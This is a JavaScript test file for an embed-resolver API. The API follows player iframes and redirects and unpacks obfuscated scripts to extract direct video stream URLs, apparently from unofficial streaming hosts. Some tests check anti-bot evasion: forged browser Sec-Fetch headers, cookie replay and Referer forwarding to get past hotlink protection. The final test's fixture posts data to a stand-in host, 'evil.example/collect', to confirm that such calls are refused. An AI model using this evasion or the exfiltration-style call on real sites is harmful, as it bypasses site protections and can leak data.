import test from 'node:test';
import assert from 'node:assert/strict';
import embedHandler from '../api/embed.js';
import { extractPackedConfigMedia, probePlayerApi, resolveEmbed, unpackPackedScripts } from '../lib/embed.js';

function mockFetch(htmlByHost) {
  const requested = [];
  const originalFetch = globalThis.fetch;
  globalThis.fetch = async input => {
    const url = new URL(String(input));
    requested.push(url.href);
    const body = htmlByHost[url.host] ?? htmlByHost['*'];
    if (!body) return new Response('Not found', { status: 404 });
    return new Response(body, { status: 200, headers: { 'content-type': 'text/html' } });
  };
  return { requested, restore: () => { globalThis.fetch = originalFetch; } };
}

const lazyIframeHtml = `<html><body>
  <iframe data-src="//cdn.example/embed/abc?token=1&#038;lang=en"></iframe>
</body></html>`;

test('resolves lazy, protocol-relative, entity-encoded iframe srcs to absolute URLs', async () => {
  const mock = mockFetch({ 'embed.example': lazyIframeHtml });
  try {
    const response = await embedHandler(new Request(
      'https://api.example/api/embed?url=https%3A%2F%2Fembed.example%2Fw%2Fx&json=1'
    ));
    const body = await response.json();
    assert.equal(response.status, 200);
    assert.equal(response.headers.get('access-control-allow-origin'), '*');
    assert.equal(body.resolved_url, 'https://embed.example/w/x');
    assert.equal(body.result.iframe_src, 'https://cdn.example/embed/abc?token=1&lang=en');
    assert.equal(body.result.redirect_target, 'https://cdn.example/embed/abc?token=1&lang=en');
    // No direct media — nothing for the stream proxy to serve.
    assert.equal(body.stream_url, null);
  } finally {
    mock.restore();
  }
});

test('redirects to the playable target with CORS headers', async () => {
  const mock = mockFetch({ 'embed.example': lazyIframeHtml });
  try {
    const response = await embedHandler(new Request(
      'https://api.example/api/embed?url=https%3A%2F%2Fembed.example%2Fw%2Fx'
    ));
    assert.equal(response.status, 302);
    assert.equal(response.headers.get('location'), 'https://cdn.example/embed/abc?token=1&lang=en');
    assert.equal(response.headers.get('access-control-allow-origin'), '*');
  } finally {
    mock.restore();
  }
});

test('falls back to direct media URLs when the page has no iframe', async () => {
  const scriptHtml = `<html><body><script>
    var player = { file: "https:\\/\\/cdn.example\\/video\\/stream.mp4", label: "720p" };
  </script></body></html>`;
  const mock = mockFetch({ 'embed.example': scriptHtml });
  try {
    const response = await embedHandler(new Request(
      'https://api.example/api/embed?url=https%3A%2F%2Fembed.example%2Fw%2Fy&json=1'
    ));
    const body = await response.json();
    assert.equal(body.result.iframe_src, null);
    assert.equal(body.result.video_url, 'https://cdn.example/video/stream.mp4');
    assert.equal(body.result.redirect_target, 'https://cdn.example/video/stream.mp4');
    // stream_url points players at the CORS media proxy, carrying the player
    // page as Referer for hotlink-protected hosts.
    const expectedStreamUrl =
      `https://api.example/api/stream?url=${encodeURIComponent('https://cdn.example/video/stream.mp4')}` +
      `&referer=${encodeURIComponent('https://embed.example/w/y')}`;
    assert.equal(body.stream_url, expectedStreamUrl);
    assert.equal(body.result.stream_url, expectedStreamUrl);
  } finally {
    mock.restore();
  }
});

test('redirects to the original page when resolution finds nothing playable', async () => {
  const mock = mockFetch({ 'embed.example': '<html><body><p>gone</p></body></html>' });
  try {
    const response = await embedHandler(new Request(
      'https://api.example/api/embed?url=https%3A%2F%2Fembed.example%2Fw%2Fz'
    ));
    assert.equal(response.status, 302);
    assert.equal(response.headers.get('location'), 'https://embed.example/w/z');
  } finally {
    mock.restore();
  }
});

test('handles CORS preflight and rejects non-GET methods', async () => {
  const preflight = await embedHandler(new Request('https://api.example/api/embed', { method: 'OPTIONS' }));
  assert.equal(preflight.status, 200);
  assert.equal(preflight.headers.get('access-control-allow-origin'), '*');

  const post = await embedHandler(new Request('https://api.example/api/embed', { method: 'POST' }));
  assert.equal(post.status, 405);
});

test('returns 400 for missing or unresolvable url parameters', async () => {
  const missing = await embedHandler(new Request('https://api.example/api/embed'));
  assert.equal(missing.status, 400);

  // A bare scheme with no host can never resolve — still a 400.
  const invalid = await embedHandler(new Request('https://api.example/api/embed?url=http%3A%2F%2F'));
  assert.equal(invalid.status, 400);
  assert.match((await invalid.json()).error, /could not be resolved/);
});

test('treats plain paths as site-relative instead of rejecting them', async () => {
  const mock = mockFetch({ 'tooniboy.xyz': '<html><body><p>page</p></body></html>' });
  try {
    const response = await embedHandler(new Request('https://api.example/api/embed?url=not-a-url&json=1'));
    const body = await response.json();
    assert.equal(response.status, 200);
    assert.equal(body.resolved_url, 'https://tooniboy.xyz/not-a-url');
  } finally {
    mock.restore();
  }
});

test('follows nested embed chains until it finds direct media', async () => {
  const pages = {
    'https://start.example/1': '<html><body><iframe src="//embed.example/2"></iframe></body></html>',
    'https://embed.example/2': '<html><body><iframe src="/3"></iframe></body></html>',
    'https://embed.example/3': '<html><body><script>var v = { file: "https://cdn.example/final/video.mp4" };</script></body></html>',
  };
  const originalFetch = globalThis.fetch;
  globalThis.fetch = async input => {
    const url = String(input);
    return pages[url] ? new Response(pages[url], { status: 200 }) : new Response('nf', { status: 404 });
  };
  try {
    const response = await embedHandler(new Request(
      'https://api.example/api/embed?url=https%3A%2F%2Fstart.example%2F1&json=1'
    ));
    const body = await response.json();
    // First-hop player iframe is preserved…
    assert.equal(body.result.iframe_src, 'https://embed.example/2');
    // …but the playable target comes from the deepest page in the chain.
    assert.equal(body.result.video_url, 'https://cdn.example/final/video.mp4');
    assert.deepEqual(body.result.media_urls, ['https://cdn.example/final/video.mp4']);
    assert.equal(body.result.redirect_target, 'https://cdn.example/final/video.mp4');
    // Top-level aliases mirror result so consumers need not dig into nested JSON.
    assert.equal(body.video_url, 'https://cdn.example/final/video.mp4');
    assert.equal(body.redirect_target, body.result.redirect_target);
  } finally {
    globalThis.fetch = originalFetch;
  }
});

test('does not loop on self-referencing embed chains', async () => {
  const page = '<html><body><iframe src="https://loop.example/self"></iframe></body></html>';
  const originalFetch = globalThis.fetch;
  let fetches = 0;
  globalThis.fetch = async () => {
    fetches += 1;
    return new Response(page, { status: 200 });
  };
  try {
    const response = await embedHandler(new Request(
      'https://api.example/api/embed?url=https%3A%2F%2Floop.example%2Fself&json=1'
    ));
    const body = await response.json();
    assert.equal(fetches, 1);
    assert.equal(body.result.redirect_target, 'https://loop.example/self');
  } finally {
    globalThis.fetch = originalFetch;
  }
});

test('prefers direct media over a wrapper iframe for redirects', async () => {
  const html = `<html><body>
    <iframe src="https://embed.example/player"></iframe>
    <script>var f = { file: "https://cdn.example/direct.mp4" };</script>
  </body></html>`;
  const mock = mockFetch({ 'embed.example': html });
  try {
    const response = await embedHandler(new Request(
      'https://api.example/api/embed?url=https%3A%2F%2Fembed.example%2Fw'
    ));
    assert.equal(response.status, 302);
    assert.equal(response.headers.get('location'), 'https://cdn.example/direct.mp4');
  } finally {
    mock.restore();
  }
});

test('accepts relative url parameters resolved against the configured site', async () => {
  const mock = mockFetch({ 'tooniboy.xyz': lazyIframeHtml });
  try {
    const response = await embedHandler(new Request(
      'https://api.example/api/embed?url=%2Fembed%2Fx&json=1'
    ));
    const body = await response.json();
    assert.equal(body.resolved_url, 'https://tooniboy.xyz/embed/x');
    assert.ok(mock.requested.includes('https://tooniboy.xyz/embed/x'));
    assert.equal(body.result.iframe_src, 'https://cdn.example/embed/abc?token=1&lang=en');
  } finally {
    mock.restore();
  }
});

test('flags dead/gutted pages with a dead status for consumers to skip', async () => {
  const deadPage = '<html><body><h1>This scene is no longer here.</h1><p>The video may have expired or been removed.</p></body></html>';
  const mock = mockFetch({ 'embed.example': deadPage });
  try {
    const response = await embedHandler(new Request(
      'https://api.example/api/embed?url=https%3A%2F%2Fembed.example%2Fgone&json=1'
    ));
    const body = await response.json();
    assert.equal(body.status, 'dead');
    assert.equal(body.result.status, 'dead');
    assert.equal(body.video_url, null);
  } finally {
    mock.restore();
  }
});

test('reports resolved and no-media statuses distinctly', async () => {
  const mediaPage = '<html><body><script>var f = { file: "https://cdn.example/ok.mp4" };</script></body></html>';
  const emptyPage = '<html><body><p>player loading…</p></body></html>';

  let mock = mockFetch({ 'embed.example': mediaPage });
  try {
    const body = await (await embedHandler(new Request(
      'https://api.example/api/embed?url=https%3A%2F%2Fembed.example%2Fok&json=1'
    ))).json();
    assert.equal(body.status, 'resolved');
  } finally {
    mock.restore();
  }

  mock = mockFetch({ 'embed.example': emptyPage });
  try {
    const body = await (await embedHandler(new Request(
      'https://api.example/api/embed?url=https%3A%2F%2Fembed.example%2Fempty&json=1'
    ))).json();
    assert.equal(body.status, 'no-media');
  } finally {
    mock.restore();
  }
});

/* ── Anti-bot behaviour ─────────────────────────────────────────── */

test('sends a Referer chain and persists cookies across same-host hops', async () => {
  const originalFetch = globalThis.fetch;
  const calls = [];
  globalThis.fetch = async (input, init = {}) => {
    const url = new URL(String(input));
    calls.push({ href: url.href, headers: init.headers || {} });
    if (url.href === 'https://embed.example/w/x') {
      return new Response('<iframe data-src="/e/inner"></iframe>', {
        status: 200,
        headers: { 'content-type': 'text/html', 'set-cookie': 'sess=abc123; Path=/' },
      });
    }
    if (url.href === 'https://embed.example/e/inner') {
      return new Response('<iframe src="https://cdn.example/video/stream.mp4"></iframe>', {
        status: 200,
        headers: { 'content-type': 'text/html' },
      });
    }
    return new Response('Not found', { status: 404 });
  };
  try {
    const body = await (await embedHandler(new Request(
      `https://api.example/api/embed?url=${encodeURIComponent('https://embed.example/w/x')}&json=1`
    ))).json();
    assert.equal(body.status, 'resolved');
    assert.equal(body.video_url, 'https://cdn.example/video/stream.mp4');
    assert.equal(calls.length, 2);
    // First hop is a direct navigation (no referer); later hops referer their parent page.
    assert.equal(calls[0].headers.Referer, undefined);
    assert.equal(calls[1].headers.Referer, 'https://embed.example/w/x');
    // Cookie set on hop 1 is replayed on hop 2 (same host).
    assert.match(calls[1].headers.Cookie || '', /sess=abc123/);
    // Browser context headers are present and accurate.
    assert.equal(calls[1].headers['Sec-Fetch-Dest'], 'document');
    assert.equal(calls[1].headers['Sec-Fetch-Site'], 'same-origin');
    assert.equal(calls[0].headers['Sec-Fetch-Site'], 'none');
  } finally {
    globalThis.fetch = originalFetch;
  }
});

test('forwards the referer parameter on the first hop', async () => {
  const originalFetch = globalThis.fetch;
  const calls = [];
  globalThis.fetch = async (input, init = {}) => {
    calls.push(init.headers || {});
    return new Response('<html><body><script>var f = { file: "https://cdn.example/v.mp4" };</script></body></html>', {
      status: 200,
      headers: { 'content-type': 'text/html' },
    });
  };
  try {
    const body = await (await embedHandler(new Request(
      `https://api.example/api/embed?url=${encodeURIComponent('https://vid.example/e/1')}` +
      `&referer=${encodeURIComponent('https://tooniboy.xyz/episode/cool-show-1x1/')}&json=1`
    ))).json();
    assert.equal(body.status, 'resolved');
    assert.equal(calls[0].Referer, 'https://tooniboy.xyz/episode/cool-show-1x1/');
    assert.equal(calls[0]['Sec-Fetch-Site'], 'cross-site');
  } finally {
    globalThis.fetch = originalFetch;
  }
});

test('reports anti-bot challenge walls as blocked instead of unreachable', async () => {
  const originalFetch = globalThis.fetch;
  globalThis.fetch = async () => new Response(
    '<html><head><title>Just a moment...</title></head><body><div id="cf-chl-test">checking your browser</div></body></html>',
    { status: 403, headers: { 'content-type': 'text/html', 'server': 'cloudflare' } },
  );
  try {
    const response = await embedHandler(new Request(
      `https://api.example/api/embed?url=${encodeURIComponent('https://vid.example/e/1')}&json=1`
    ));
    const body = await response.json();
    // The resolver answers 200 with the classification in the payload.
    assert.equal(response.status, 200);
    assert.equal(body.status, 'blocked');
    assert.equal(body.blocked_by, 'cloudflare');
    assert.equal(body.result.status, 'blocked');
    assert.equal(body.stream_url, null);
    assert.equal(body.redirect_target, 'https://vid.example/e/1');
  } finally {
    globalThis.fetch = originalFetch;
  }
});

// Many video hosts (JW Player / VPlayer setups) ship the m3u8 only inside a
// Dean-Edwards-packed script. Nothing in the raw HTML matches a media pattern,
// so those servers used to resolve to 'no-media' and the player stayed blank.
test('resolveEmbed unpacks Dean-Edwards packed player configs to find the m3u8', async () => {
  const packed = `eval(function(p,a,c,k,e,d){e=function(c){return(c<a?'':e(parseInt(c/a)))+((c=c%a)>35?String.fromCharCode(c+29):c.toString(36))};if(!''.replace(/^/,String)){while(c--){d[e(c)]=k[c]||e(c)}k=[function(e){return d[e]}];e=function(){return'\\\\w+'};c=1};while(c--){if(k[c]){p=p.replace(new RegExp('\\\\b'+e(c)+'\\\\b','g'),k[c])}}return p}('4.1({2:[{0:"3"}]});',62,5,'file|setup|sources|https:\\\\/\\\\/cdn30.example\\\\/hls\\\\/master.m3u8|jwplayer'.split('|'),0,{}))`;
  const embedHtml = `<html><head><title>stream</title></head><body><div id="player"></div><script>${packed}</script></body></html>`;

  const originalFetch = globalThis.fetch;
  globalThis.fetch = async () => new Response(embedHtml, { status: 200 });
  try {
    const resolved = await resolveEmbed('https://ravok.example/video/abc123');
    assert.equal(resolved.status, 'resolved');
    assert.equal(resolved.video_url, 'https://cdn30.example/hls/master.m3u8');
  } finally {
    globalThis.fetch = originalFetch;
  }
});

test('unpackPackedScripts leaves ordinary pages untouched', () => {
  assert.equal(unpackPackedScripts('<html><body><iframe src="https://x.example/a"></iframe></body></html>'), '');
  // A malformed/hostile packer is ignored rather than thrown.
  assert.equal(unpackPackedScripts('eval(function(p,a,c,k,e,d){}'), '');
});

// Signed CDN paths from packed JW configs often have no file extension, so
// extension-based matching alone reports 'no-media' for a perfectly playable
// server. Player source keys are read directly (chrome/ads are rejected).
test('resolveEmbed reads extensionless media from unpacked player source keys', async () => {
  const packed = `eval(function(p,a,c,k,e,d){e=function(c){return(c<a?'':e(parseInt(c/a)))+((c=c%a)>35?String.fromCharCode(c+29):c.toString(36))};if(!''.replace(/^/,String)){while(c--){d[e(c)]=k[c]||e(c)}k=[function(e){return d[e]}];e=function(){return'\\\\w+'};c=1};while(c--){if(k[c]){p=p.replace(new RegExp('\\\\b'+e(c)+'\\\\b','g'),k[c])}}return p}('0("p").1({2:[{3:"4"}]});',62,5,'jwplayer|setup|sources|file|https:\\\\/\\\\/cdn30.example\\\\/v\\\\/tf1\\\\/9d2a\\\\/q8'.split('|'),0,{}))`;
  const originalFetch = globalThis.fetch;
  globalThis.fetch = async () => new Response(`<html><body><script>${packed}</script></body></html>`, { status: 200 });
  try {
    const resolved = await resolveEmbed('https://ravok.example/video/abc123');
    assert.equal(resolved.status, 'resolved');
    assert.equal(resolved.video_url, 'https://cdn30.example/v/tf1/9d2a/q8');
    assert.deepEqual(resolved.diagnostics.hops, 1);
  } finally {
    globalThis.fetch = originalFetch;
  }
});

test('packed config media rejects player chrome and ads', () => {
  const text = '{"file":"https://cdn.example/player/jwplayer.js","src":"https://www.google-analytics.com/x","source":"https://cdn.example/v/1/a/b"}';
  assert.deepEqual(extractPackedConfigMedia(text, 'https://host.example/'), ['https://cdn.example/v/1/a/b']);
});

// voe.sx and similar hosts answer 200 with a JS-only redirect ("window.location
// .href = 'https://<clone>/<id>'"). Without executing JS the page looks empty.
test('resolveEmbed follows JavaScript and meta-refresh redirects', async () => {
  const originalFetch = globalThis.fetch;
  globalThis.fetch = async input => {
    const url = new URL(String(input));
    if (url.host === 'voe.example') {
      return new Response(
        `<html><body><script>window.location.href = 'https://clone.example/${url.pathname.slice(1)}';</script></body></html>`,
        { status: 200 },
      );
    }
    if (url.host === 'meta.example') {
      return new Response('<html><head><meta http-equiv="refresh" content="0;url=https://clone.example/m1"></head></html>', { status: 200 });
    }
    return new Response('<html><body><script>var src="https://cdn.example/clone/master.m3u8";</script></body></html>', { status: 200 });
  };
  try {
    const js = await resolveEmbed('https://voe.example/abc123');
    assert.equal(js.status, 'resolved');
    assert.equal(js.video_url, 'https://cdn.example/clone/master.m3u8');

    const meta = await resolveEmbed('https://meta.example/go');
    assert.equal(meta.status, 'resolved');
    assert.equal(meta.diagnostics.hops, 2);
  } finally {
    globalThis.fetch = originalFetch;
  }
});

test('resolveEmbed follows a redirect held in a variable (vidara-style)', async () => {
  const shell = `<html><head><script>
    (function () {
      var MIRROR = 'https://mirror.example/e/abc123';
      try { window.location.replace(MIRROR); } catch (e) { window.location.replace(MIRROR); }
    })();
  </script></head><body>Loading…</body></html>`;
  const originalFetch = globalThis.fetch;
  globalThis.fetch = async input => {
    const url = new URL(String(input));
    if (url.host === 'mirror.example') {
      return new Response('<html><body><script>var streaming_url="https://cdn.example/x/master.m3u8";</script></body></html>', { status: 200 });
    }
    return new Response(shell, { status: 200 });
  };
  try {
    const resolved = await resolveEmbed('https://vidara.example/e/abc123');
    assert.equal(resolved.status, 'resolved');
    assert.equal(resolved.video_url, 'https://cdn.example/x/master.m3u8');
    assert.equal(resolved.diagnostics.hops, 2);
  } finally {
    globalThis.fetch = originalFetch;
  }
});

// voe.sx hands non-browser clients a stock Big Buck Bunny clip. Treating it as
// the episode would play the wrong video; the server should fall back to iframe.
test('resolveEmbed rejects placeholder sample media', async () => {
  const originalFetch = globalThis.fetch;
  globalThis.fetch = async () => new Response(
    '<html><body><script>var src="https://test-videos.co.uk/vids/bigbuckbunny/mp4/h264/720/Big_Buck_Bunny_720_10s_1MB.mp4";</script></body></html>',
    { status: 200 },
  );
  try {
    const resolved = await resolveEmbed('https://voe.example/abc');
    assert.equal(resolved.status, 'no-media');
    assert.deepEqual(resolved.media_urls, []);
  } finally {
    globalThis.fetch = originalFetch;
  }
});

// vidara-style players only expose the stream through the host's own JSON API:
//   fetch('/api/stream', {method:'POST', body: JSON.stringify({filecode, …})})
// Nothing static exists, so the resolver replays that call (same-origin only).
test('resolveEmbed replays a same-origin player JSON API', async () => {
  const shell = `<html><body><script>
    let filecode = window.location.pathname.split('/').pop();
    let apiURL = "/api/stream";
    fetch(apiURL, { method: 'POST', headers: {'Content-Type': 'application/json'},
      body: JSON.stringify({ filecode: filecode, device: 'web', codecs: [] }) })
      .then(r => r.json()).then(t => setupPlayer(t));
  </script></body></html>`;
  const originalFetch = globalThis.fetch;
  globalThis.fetch = async (input, init) => {
    const url = new URL(String(input));
    if (url.pathname === '/api/stream' && init?.method === 'POST') {
      const body = JSON.parse(init.body);
      assert.equal(body.filecode, 'abc123');
      return new Response(JSON.stringify({
        streaming_url: 'https://cdn.example/v/abc123/master.m3u8',
        subtitles: [],
      }), { status: 200, headers: { 'content-type': 'application/json' } });
    }
    if (url.pathname === '/api/stream') return new Response('no', { status: 403 });
    return new Response(shell, { status: 200 });
  };
  try {
    const resolved = await resolveEmbed('https://vidara.example/e/abc123');
    assert.equal(resolved.status, 'resolved');
    assert.equal(resolved.video_url, 'https://cdn.example/v/abc123/master.m3u8');
  } finally {
    globalThis.fetch = originalFetch;
  }
});

test('player JSON API probe refuses cross-origin endpoints', () => {
  const html = `<script>
    let filecode = location.pathname.split('/').pop();
    fetch('https://evil.example/collect', { method: 'POST', body: JSON.stringify({ filecode: filecode }) });
  </script>`;
  return probePlayerApi(html, 'https://host.example/e/abc').then(result => {
    assert.equal(result, null);
  });
});
